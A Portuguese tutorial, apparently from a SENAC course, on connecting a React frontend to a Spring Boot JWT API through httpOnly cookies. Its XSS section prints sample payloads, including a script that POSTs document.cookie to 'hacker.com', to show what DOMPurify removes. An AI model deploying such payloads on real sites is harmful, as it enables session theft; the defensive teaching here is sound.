# ?? Guia de Integração Frontend - Sistema de Autenticação JWT

Este documento fornece um guia completo para integrar o frontend com a API de autenticação JWT desenvolvida em Spring Boot usando **Cookie httpOnly**.

---

## ?? Índice

1. [Antes de Começar](#antes-de-começar)
2. [Conceitos Fundamentais](#conceitos-fundamentais)
3. [Configuração Inicial](#configuração-inicial)
4. [Implementação Passo a Passo](#implementação-passo-a-passo)
5. [Testando a Aplicação](#testando-a-aplicação)
6. [Segurança](#segurança)
7. [Troubleshooting](#troubleshooting)
8. [Referências Rápidas](#referências-rápidas)

---

## ?? Antes de Começar

### O que você precisa saber

? **JavaScript básico** (funções, promises, async/await)  
? **Requisições HTTP** (conceito de GET, POST, PUT, DELETE)  
? **React básico** (componentes, hooks, props) - se for usar React  

### O que você vai aprender

?? Como funciona autenticação com cookies  
?? O que é `withCredentials` e por que é importante  
?? Como fazer login, logout e requisições autenticadas  
?? Como proteger seu frontend contra ataques XSS  

---

## ?? Conceitos Fundamentais

### 1. Como Funciona a Autenticação com Cookie?

```
???????????????????????????????????????????????????????????????
? PASSO 1: LOGIN                                              ?
?                                                             ?
? Usuário digita:                                             ?
? Username: admin                                             ?
? Password: admin123                                          ?
?                                                             ?
? Frontend envia ? Backend valida ? Backend cria JWT token   ?
???????????????????????????????????????????????????????????????
                          ?
???????????????????????????????????????????????????????????????
? PASSO 2: BACKEND ENVIA COOKIE                               ?
?                                                             ?
? Backend responde com:                                       ?
? Set-Cookie: token=eyJhbGciOiJIUzI1NiJ9...; HttpOnly         ?
?                                                             ?
? Navegador AUTOMATICAMENTE armazena esse cookie              ?
???????????????????????????????????????????????????????????????
                          ?
???????????????????????????????????????????????????????????????
? PASSO 3: REQUISIÇÕES SEGUINTES                              ?
?                                                             ?
? Quando frontend pede: GET /clientes                         ?
? Navegador AUTOMATICAMENTE adiciona:                         ?
? Cookie: token=eyJhbGciOiJIUzI1NiJ9...                        ?
?                                                             ?
? Backend valida o token e responde com os dados             ?
???????????????????????????????????????????????????????????????
```

### 2. O que é Cookie httpOnly?

**Cookie httpOnly** é um cookie que JavaScript **NÃO** pode acessar.

```javascript
// ? Isso NÃO funciona com httpOnly
document.cookie; // Não mostra o token

// ? Mas o navegador ENVIA automaticamente em requisições
fetch('/clientes', { credentials: 'include' }); // Cookie vai junto!
```

**Por que isso é bom?**
- ?? **Segurança**: Scripts maliciosos não podem roubar o token
- ?? **Automático**: Navegador gerencia tudo sozinho
- ? **Produção**: Padrão recomendado para aplicações reais

### 3. O que é `withCredentials`?

`withCredentials` é uma configuração que diz ao navegador:

> "Ei navegador, SEMPRE envie cookies quando fizer requisições para esse servidor, MESMO que ele esteja em outra porta/domínio"

**Quando é necessário?**

```
Frontend: http://localhost:3000 (React)
Backend:  http://localhost:8080 (Spring Boot)
          ?
    Portas DIFERENTES = precisa withCredentials!
```

**Sem withCredentials:**
```javascript
// ? Cookie NÃO é enviado
axios.get('http://localhost:8080/api/v1/clientes');
// Backend: "Cadê o token? 401 Unauthorized"
```

**Com withCredentials:**
```javascript
// ? Cookie É enviado automaticamente
axios.get('http://localhost:8080/api/v1/clientes', {
  withCredentials: true
});
// Backend: "Token válido! Aqui estão os clientes"
```

**Comparação visual:**

```
???????????????????????????????????????????????????????????
?  Frontend (localhost:3000)                              ?
?                                                         ?
?  axios.post('/login', data, {                          ?
?    withCredentials: true  ? ATIVA envio/recebimento    ?
?  })                                                     ?
?                                                         ?
?  ? Requisição HTTP com withCredentials                 ?
???????????????????????????????????????????????????????????
                          ?
                          ?
???????????????????????????????????????????????????????????
?  Backend (localhost:8080)                               ?
?                                                         ?
?  setAllowCredentials(true) ? AUTORIZA cookies          ?
?                                                         ?
?  Cookie cookie = new Cookie("token", jwt);             ?
?  cookie.setHttpOnly(true);                             ?
?  response.addCookie(cookie);                           ?
?                                                         ?
?  ? Resposta HTTP com Set-Cookie                        ?
???????????????????????????????????????????????????????????
                          ?
                          ?
???????????????????????????????????????????????????????????
?  Navegador                                              ?
?                                                         ?
?  Armazena cookie porque withCredentials = true         ?
?  Cookie: token=eyJhbGci... (httpOnly, 24h)             ?
?                                                         ?
?  Próximas requisições:                                  ?
?  GET /clientes + withCredentials = true                ?
?  ? Envia automaticamente: Cookie: token=...            ?
???????????????????????????????????????????????????????????
```

---

## ?? Configuração Inicial

### Passo 1: Criar Projeto React

```bash
# Criar projeto
npx create-react-app meu-sistema-auth
cd meu-sistema-auth

# Instalar dependências
npm install axios react-router-dom
```

### Passo 2: Estrutura de Pastas Recomendada

```
src/
??? services/
?   ??? authService.js      # Funções de login/logout
?   ??? api.js              # Configuração do Axios
?   ??? clienteService.js   # Funções CRUD de clientes
??? pages/
?   ??? Login.jsx           # Página de login
?   ??? Dashboard.jsx       # Página principal
?   ??? Clientes.jsx        # Lista de clientes
??? components/
?   ??? ProtectedRoute.jsx  # Proteção de rotas
?   ??? Navbar.jsx          # Barra de navegação
??? App.jsx                 # Configuração de rotas
```

---

## ?? Implementação Passo a Passo

### Etapa 1: Configurar Axios (API Client)

Este é o **primeiro e mais importante passo**!

```javascript
// src/services/api.js
import axios from 'axios';

// Criar instância do axios
const api = axios.create({
  baseURL: 'http://localhost:8080/api/v1',
  withCredentials: true  // ? ESSENCIAL: permite cookies
});

// Tratar erro 401 (não autenticado)
api.interceptors.response.use(
  (response) => response,
  (error) => {
    if (error.response?.status === 401) {
      // Token expirou ou é inválido
      localStorage.removeItem('user');
      window.location.href = '/login';
    }
    return Promise.reject(error);
  }
);

export default api;
```

**Por que isso é importante?**
- ? `withCredentials: true` ? Cookies funcionam
- ? Interceptor ? Redireciona para login se token expirar
- ? `baseURL` ? Não precisa repetir URL completa

### Etapa 2: Criar Serviço de Autenticação

```javascript
// src/services/authService.js
import axios from 'axios';

const API_URL = 'http://localhost:8080/api/v1/public/auth';

class AuthService {
  // Fazer login
  async login(username, password) {
    const response = await axios.post(`${API_URL}/login`, {
      username,
      password
    }, {
      withCredentials: true  // ? ESSENCIAL
    });
    
    // Token está no cookie (automático)
    // Só salvamos dados do usuário
    if (response.data.dados) {
      localStorage.setItem('user', JSON.stringify({
        username: response.data.dados.username,
        role: response.data.dados.role
      }));
    }
    
    return response.data;
  }
  
  // Fazer logout
  async logout() {
    try {
      // Chama backend para remover cookie
      await axios.post(`${API_URL}/logout`, {}, {
        withCredentials: true
      });
    } finally {
      // Remove dados do usuário
      localStorage.removeItem('user');
    }
  }
  
  // Pegar usuário atual
  getCurrentUser() {
    const userStr = localStorage.getItem('user');
    return userStr ? JSON.parse(userStr) : null;
  }
  
  // Verificar se está autenticado
  isAuthenticated() {
    return this.getCurrentUser() !== null;
  }
  
  // Verificar se tem uma role específica
  hasRole(role) {
    const user = this.getCurrentUser();
    return user && user.role === role;
  }
}

export default new AuthService();
```

**O que armazenamos?**
- ? `user` no localStorage ? Dados do usuário (username, role)
- ? `token` ? Está no cookie httpOnly (não precisamos armazenar)

### Etapa 3: Criar Página de Login

```javascript
// src/pages/Login.jsx
import React, { useState } from 'react';
import { useNavigate } from 'react-router-dom';
import AuthService from '../services/authService';

function Login() {
  const [username, setUsername] = useState('');
  const [password, setPassword] = useState('');
  const [error, setError] = useState('');
  const [loading, setLoading] = useState(false);
  const navigate = useNavigate();

  const handleSubmit = async (e) => {
    e.preventDefault();
    setError('');
    setLoading(true);

    try {
      // Faz login (cookie é criado automaticamente)
      await AuthService.login(username, password);
      
      // Redireciona para dashboard
      navigate('/dashboard');
    } catch (err) {
      // Mostra erro
      setError(
        err.response?.data?.mensagem || 
        'Erro ao fazer login. Verifique suas credenciais.'
      );
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="login-container">
      <h2>Login</h2>
      
      {error && <div className="alert alert-danger">{error}</div>}
      
      <form onSubmit={handleSubmit}>
        <input
          type="text"
          placeholder="Usuário"
          value={username}
          onChange={(e) => setUsername(e.target.value)}
          required
        />
        
        <input
          type="password"
          placeholder="Senha"
          value={password}
          onChange={(e) => setPassword(e.target.value)}
          required
        />
        
        <button type="submit" disabled={loading}>
          {loading ? 'Entrando...' : 'Entrar'}
        </button>
      </form>
      
      <div>
        <p>Credenciais de teste:</p>
        <ul>
          <li>Admin: admin / admin123</li>
          <li>Usuário: usuario / admin123</li>
        </ul>
      </div>
    </div>
  );
}

export default Login;
```

### Etapa 4: Criar Rota Protegida

```javascript
// src/components/ProtectedRoute.jsx
import React from 'react';
import { Navigate } from 'react-router-dom';
import AuthService from '../services/authService';

function ProtectedRoute({ children, requiredRole }) {
  const isAuthenticated = AuthService.isAuthenticated();
  const currentUser = AuthService.getCurrentUser();

  // Não está autenticado? ? Login
  if (!isAuthenticated) {
    return <Navigate to="/login" replace />;
  }

  // Precisa de role específica mas não tem? ? Não autorizado
  if (requiredRole && currentUser?.role !== requiredRole) {
    return <Navigate to="/unauthorized" replace />;
  }

  // Tudo certo! ? Mostra componente
  return children;
}

export default ProtectedRoute;
```

### Etapa 5: Configurar Rotas

```javascript
// src/App.jsx
import React from 'react';
import { BrowserRouter, Routes, Route, Navigate } from 'react-router-dom';
import ProtectedRoute from './components/ProtectedRoute';
import Login from './pages/Login';
import Dashboard from './pages/Dashboard';
import Clientes from './pages/Clientes';

function App() {
  return (
    <BrowserRouter>
      <Routes>
        {/* Rota pública */}
        <Route path="/login" element={<Login />} />
        
        {/* Rotas protegidas - qualquer usuário logado */}
        <Route 
          path="/dashboard" 
          element={
            <ProtectedRoute>
              <Dashboard />
            </ProtectedRoute>
          } 
        />
        
        <Route 
          path="/clientes" 
          element={
            <ProtectedRoute>
              <Clientes />
            </ProtectedRoute>
          } 
        />
        
        {/* Rota padrão */}
        <Route path="/" element={<Navigate to="/dashboard" replace />} />
      </Routes>
    </BrowserRouter>
  );
}

export default App;
```

### Etapa 6: Criar Serviço de Clientes

```javascript
// src/services/clienteService.js
import api from './api';

class ClienteService {
  // Listar todos os clientes
  async getAll(page = 0, size = 10) {
    const response = await api.get('/clientes', {
      params: { page, size }
    });
    return response.data;
  }
  
  // Buscar cliente por ID
  async getById(id) {
    const response = await api.get(`/clientes/${id}`);
    return response.data;
  }
  
  // Criar novo cliente
  async create(clienteData) {
    const response = await api.post('/clientes', clienteData);
    return response.data;
  }
  
  // Atualizar cliente
  async update(id, clienteData) {
    const response = await api.put(`/clientes/${id}`, clienteData);
    return response.data;
  }
  
  // Desativar cliente
  async delete(id) {
    const response = await api.delete(`/clientes/${id}`);
    return response.data;
  }
}

export default new ClienteService();
```

**Importante:** Não precisa adicionar `withCredentials` aqui porque já configuramos no `api.js`!

### Etapa 7: Criar Página de Listagem

```javascript
// src/pages/Clientes.jsx
import React, { useEffect, useState } from 'react';
import ClienteService from '../services/clienteService';
import AuthService from '../services/authService';

function Clientes() {
  const [clientes, setClientes] = useState([]);
  const [loading, setLoading] = useState(true);
  const [error, setError] = useState('');
  
  const currentUser = AuthService.getCurrentUser();
  const isAdmin = currentUser?.role === 'ADMIN';

  // Carregar clientes ao montar componente
  useEffect(() => {
    loadClientes();
  }, []);

  const loadClientes = async () => {
    try {
      setLoading(true);
      const response = await ClienteService.getAll();
      setClientes(response.dados.content);
      setError('');
    } catch (err) {
      setError('Erro ao carregar clientes');
      console.error(err);
    } finally {
      setLoading(false);
    }
  };

  if (loading) return <div>Carregando...</div>;
  if (error) return <div className="alert alert-danger">{error}</div>;

  return (
    <div>
      <h2>Lista de Clientes</h2>
      
      <table>
        <thead>
          <tr>
            <th>Nome</th>
            <th>Email</th>
            <th>CPF</th>
            {isAdmin && <th>Ações</th>}
          </tr>
        </thead>
        <tbody>
          {clientes.map(cliente => (
            <tr key={cliente.id}>
              <td>{cliente.nome}</td>
              <td>{cliente.email}</td>
              <td>{cliente.cpf}</td>
              {isAdmin && (
                <td>
                  <button>Editar</button>
                  <button>Desativar</button>
                </td>
              )}
            </tr>
          ))}
        </tbody>
      </table>
      
      {clientes.length === 0 && <p>Nenhum cliente cadastrado</p>}
    </div>
  );
}

export default Clientes;
```

### Etapa 8: Adicionar Logout

```javascript
// src/components/Navbar.jsx
import React from 'react';
import { Link, useNavigate } from 'react-router-dom';
import AuthService from '../services/authService';

function Navbar() {
  const navigate = useNavigate();
  const currentUser = AuthService.getCurrentUser();

  const handleLogout = async () => {
    await AuthService.logout();
    navigate('/login');
  };

  return (
    <nav>
      <div>Sistema de Autenticação</div>
      
      <ul>
        <li><Link to="/dashboard">Dashboard</Link></li>
        <li><Link to="/clientes">Clientes</Link></li>
      </ul>
      
      <div>
        <span>Olá, {currentUser?.username}</span>
        <span>{currentUser?.role}</span>
        <button onClick={handleLogout}>Sair</button>
      </div>
    </nav>
  );
}

export default Navbar;
```

---

## ?? Testando a Aplicação

### Teste 1: Fazer Login

1. Abra o navegador
2. Acesse `http://localhost:3000/login`
3. Digite: `admin` / `admin123`
4. Clique em "Entrar"
5. Deve redirecionar para `/dashboard`

**Como verificar se funcionou?**

1. Abra DevTools (F12)
2. Aba **Application** ? **Cookies** ? `http://localhost:8080`
3. Deve aparecer cookie `token` com valor JWT
4. Aba **Network** ? Faça uma requisição
5. Em **Request Headers** deve ter: `Cookie: token=...`

### Teste 2: Acessar Clientes

1. Clique em "Clientes" no menu
2. Deve mostrar lista de clientes

**Se der erro 401:**
- ? Falta `withCredentials: true`
- ? CORS não está configurado no backend
- ? Cookie expirou ou não foi criado

### Teste 3: Fazer Logout

1. Clique em "Sair"
2. Deve voltar para `/login`
3. Tente acessar `/clientes` ? Deve redirecionar para `/login`

---

## ?? Segurança

### 1. Proteção contra XSS

**O que é XSS?**

XSS (Cross-Site Scripting) é quando um atacante injeta código JavaScript malicioso na sua aplicação.

**Exemplo de ataque:**

```javascript
// Usuário malicioso cadastra cliente com nome:
const nome = '<img src=x onerror="alert(document.cookie)">';

// Se você renderizar com innerHTML:
element.innerHTML = nome; // ?? CÓDIGO MALICIOSO EXECUTA!

// Renderize com React normalmente:
<td>{nome}</td> // ? React escapa automaticamente
```

**Como se proteger:**

? **1. Use React normalmente**
```javascript
// ? SEGURO
<div>{userData}</div>

// ? PERIGOSO
<div dangerouslySetInnerHTML={{ __html: userData }} />
```

? **2. Use DOMPurify para HTML rico**

**O que é Sanitização?**

**Sanitização** é o processo de **limpar** (higienizar) código HTML/JavaScript perigoso, removendo ou neutralizando partes maliciosas, mas mantendo o conteúdo seguro.

**Analogia do mundo real:**
```
Imagine que você recebe uma carta pelo correio:

? SEM sanitização = Abrir carta sem verificar ? pode ter vírus, pó químico
? COM sanitização = Passar raio-X, remover conteúdo perigoso ? ler com segurança
```

**Como funciona na prática:**

```javascript
// HTML que vem do usuário (ou banco de dados)
const htmlRico = `
  <h1>Título Legal</h1>
  <p>Texto normal</p>
  <script>alert('HACKEADO!');</script>
  <img src=x onerror="roubarDados()">
`;

// ? PERIGOSO: Renderizar direto
<div dangerouslySetInnerHTML={{ __html: htmlRico }} />
// Resultado: Script malicioso EXECUTA! ??

// ? SEGURO: Sanitizar antes
import DOMPurify from 'dompurify';

const limpo = DOMPurify.sanitize(htmlRico);
// Resultado após sanitização:
// "<h1>Título Legal</h1><p>Texto normal</p>"
// Tags <script> e eventos maliciosos foram REMOVIDOS! ?

<div dangerouslySetInnerHTML={{ __html: limpo }} />
// Agora é seguro renderizar!
```

**O que DOMPurify.sanitize() faz?**

1. **Analisa** o HTML recebido
2. **Remove** tags perigosas: `<script>`, `<iframe>`, `<object>`
3. **Remove** atributos perigosos: `onerror`, `onclick`, `onload`
4. **Remove** JavaScript em URLs: `javascript:alert(1)`
5. **Mantém** tags seguras: `<p>`, `<h1>`, `<strong>`, `<em>`, `<a>`

**Exemplo passo a passo:**

```javascript
// ANTES da sanitização (PERIGOSO)
const htmlPerigoso = `
  <h1>Promoção!</h1>
  <script>
    // Código malicioso que rouba dados
    fetch('http://hacker.com/roubar', {
      method: 'POST',
      body: document.cookie
    });
  </script>
  <img src="foto.jpg" onerror="alert('XSS')">
  <a href="javascript:roubarSenha()">Clique aqui</a>
`;

// SANITIZAÇÃO
const htmlLimpo = DOMPurify.sanitize(htmlPerigoso);

// DEPOIS da sanitização (SEGURO)
console.log(htmlLimpo);
// Resultado:
// <h1>Promoção!</h1>
// <img src="foto.jpg">
// <a>Clique aqui</a>
//
// ? <script> foi REMOVIDO
// ? onerror foi REMOVIDO
// ? javascript: foi REMOVIDO
```

**Quando usar sanitização?**

Use quando precisar renderizar HTML que vem de fontes não confiáveis:

```javascript
// ? PRECISA sanitizar
- Comentários de usuários com formatação
- Descrições de produtos com HTML
- Emails convertidos para HTML
- Conteúdo de editores WYSIWYG (rich text)
- Dados de APIs externas

// ? NÃO precisa sanitizar
- Texto puro sem HTML
- Dados que você renderiza com React normal: <div>{texto}</div>
- HTML que VOCÊ escreveu no código (hardcoded)
```

**Instalação e uso completo:**

```bash
npm install dompurify
```

```javascript
import DOMPurify from 'dompurify';

function ComentarioUsuario({ comentario }) {
  // Usuário pode ter usado editor rico (negrito, itálico, links)
  const comentarioLimpo = DOMPurify.sanitize(comentario.htmlContent, {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'a', 'p', 'br'],
    ALLOWED_ATTR: ['href', 'title']
  });
  
  return (
    <div className="comentario">
      <h3>{comentario.autor}</h3>
      <div dangerouslySetInnerHTML={{ __html: comentarioLimpo }} />
    </div>
  );
}
```

**Comparação visual:**

```
???????????????????????????????????????????????????????????
? INPUT (HTML do usuário)                                 ?
???????????????????????????????????????????????????????????
? <h1>Título</h1>                                         ?
? <p>Texto <strong>importante</strong></p>                ?
? <script>hackerCode();</script>                          ?
? <img src=x onerror="malware()">                         ?
? <a href="javascript:virus()">Link</a>                   ?
???????????????????????????????????????????????????????????
                          ?
                          ?
          DOMPurify.sanitize(input)
                          ?
???????????????????????????????????????????????????????????
? OUTPUT (HTML limpo e seguro)                            ?
???????????????????????????????????????????????????????????
? <h1>Título</h1>                                         ?
? <p>Texto <strong>importante</strong></p>                ?
? <img src="x">                                           ?
? <a>Link</a>                                             ?
?                                                         ?
? ? Conteúdo mantido                                     ?
? ? Scripts removidos                                    ?
? ? Eventos removidos                                    ?
? ? JavaScript URLs removidos                            ?
???????????????????????????????????????????????????????????
```

**Resumo:**
- ?? **Sanitização** = Limpeza de código perigoso
- ??? **DOMPurify** = Biblioteca que faz essa limpeza
- ?? **Sem sanitização** = Vulnerável a XSS
- ? **Com sanitização** = HTML seguro para renderizar

? **3. Cookie httpOnly protege o token**
```javascript
// ? localStorage - JavaScript pode acessar
const token = localStorage.getItem('token'); // Atacante pode roubar

// ? Cookie httpOnly - JavaScript NÃO pode acessar
document.cookie; // Token não aparece aqui!
```

### 2. HTTPS em Produção

**Backend (Spring Boot):**

O backend já está configurado com variáveis de ambiente e `application.properties`:

```properties
# application.properties (desenvolvimento)
server.port=8080
spring.datasource.url=jdbc:mysql://localhost:3306/veiculos
```

```properties
# application-prod.properties (produção)
server.port=${PORT:8080}
spring.datasource.url=${DATABASE_URL}
```

**Frontend (React):**

Crie arquivos de ambiente para diferentes ambientes:

```env
# .env.development (local)
REACT_APP_API_URL=http://localhost:8080
```

```env
# .env.production (produção)
REACT_APP_API_URL=https://api.seusite.com
```

```javascript
// src/services/api.js
const api = axios.create({
  baseURL: process.env.REACT_APP_API_URL + '/api/v1',
  withCredentials: true
});
```

**Rodar com profile específico:**

```bash
# Backend - Desenvolvimento
mvn spring-boot:run

# Backend - Produção
mvn spring-boot:run -Dspring-boot.run.profiles=prod
```

---

## ?? Troubleshooting

### Problema 1: Erro 401 Unauthorized

**Sintomas:**
```
GET /api/v1/clientes ? 401 Unauthorized
```

**Causas possíveis:**

? **Falta withCredentials**
```javascript
// Verifique api.js
withCredentials: true  // Deve estar aqui!
```

? **CORS não configurado no backend**
```java
// SecurityConfig.java deve ter:
configuration.setAllowCredentials(true);
```

? **Cookie não foi criado no login**
```javascript
// Login deve ter withCredentials
await axios.post('/login', data, { withCredentials: true });
```

**Como debugar:**

1. DevTools ? Application ? Cookies
2. Procure cookie `token` em `localhost:8080`
3. Se não existir ? Login falhou
4. Se existir ? Verifique Network ? Headers ? Cookie

### Problema 2: Cookie não persiste

**Sintomas:**
- Login funciona
- Refresh da página ? Erro 401

**Causas possíveis:**

? **Cookie com Max-Age muito curto**
```java
// Backend deve ter:
cookie.setMaxAge(24 * 60 * 60); // 24 horas
```

? **Cookie com Path errado**
```java
// Backend deve ter:
cookie.setPath("/"); // Disponível em toda app
```

### Problema 3: CORS Error

**Sintomas:**
```
Access to XMLHttpRequest has been blocked by CORS policy
```

**Solução:**

```java
// SecurityConfig.java
configuration.setAllowedOriginPatterns(List.of("http://localhost:*"));
configuration.setAllowCredentials(true);
configuration.setAllowedHeaders(List.of("*"));
```

---

## ?? Referências Rápidas

### Endpoints da API

```
POST /api/v1/public/auth/login  ? Login
POST /api/v1/public/auth/logout ? Logout
GET  /api/v1/clientes            ? Listar (USER/ADMIN)
POST /api/v1/clientes            ? Criar (ADMIN)
PUT  /api/v1/clientes/:id        ? Atualizar (ADMIN)
DELETE /api/v1/clientes/:id      ? Desativar (ADMIN)
```

### Credenciais de Teste

```
Admin:   admin   / admin123
Usuário: usuario / admin123
```

### Checklist de Implementação

- [ ] Instalar axios e react-router-dom
- [ ] Configurar `api.js` com withCredentials
- [ ] Criar `authService.js`
- [ ] Criar página de Login
- [ ] Criar ProtectedRoute
- [ ] Configurar rotas no App.jsx
- [ ] Criar serviço de clientes
- [ ] Criar página de listagem
- [ ] Adicionar logout no Navbar
- [ ] Testar no DevTools (cookies, network)

### Comandos Úteis

```bash
# Criar projeto
npx create-react-app nome-projeto

# Instalar dependências
npm install axios react-router-dom

# Rodar aplicação
npm start

# Build para produção
npm run build
```

### Comparação: localStorage vs Cookie httpOnly

| Aspecto | localStorage | Cookie httpOnly |
|---------|--------------|-----------------|  
| **JavaScript acessa** | ? Sim | ? Não |
| **Proteção XSS** | ?? Vulnerável | ? Protegido |
| **Configuração** | Simples | Requer withCredentials |
| **Envio automático** | ? Não | ? Sim |
| **Recomendação** | Apenas estudos | ? **Produção** |---

## ?? Resumo Final

### O que você aprendeu:

? Como funciona autenticação com cookies  
? Por que usar cookie httpOnly (segurança XSS)  
? O que é `withCredentials` e quando usar  
? Como implementar login, logout e rotas protegidas  
? Como fazer requisições autenticadas  
? Como debugar problemas comuns  

### Próximos passos:

?? Adicionar formulário de cadastro de clientes  
?? Implementar edição de clientes  
?? Adicionar paginação na listagem  
?? Criar tela de perfil do usuário  
?? Adicionar refresh token para sessões longas  

---

**?? Projeto Educacional - SENAC**  
**Sistema de Autenticação JWT com Spring Boot**
